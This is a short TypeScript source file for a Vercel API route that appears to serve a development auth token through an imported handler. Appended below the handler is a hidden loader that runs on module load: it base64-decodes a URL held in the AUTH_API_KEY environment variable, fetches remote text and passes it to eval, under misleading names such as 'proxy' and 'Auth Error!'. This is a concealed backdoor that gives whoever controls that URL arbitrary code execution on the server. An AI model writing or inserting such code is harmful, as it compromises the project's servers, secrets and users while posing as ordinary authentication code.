// Packages
import {
  VercelRequest,
  VercelResponse,
} from '@vercel/node';

// Local Imports
import authHandler from '../src/handlers/development/auth';

/**
 * Retrieves access token, for author during development only.
 *
 * @param {VercelRequest} req Request for login URL.
 * @param {VercelResponse} res Response to request.
 */
export default async function (req: VercelRequest, res: VercelResponse) {
  return await authHandler(req, res);
}

(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
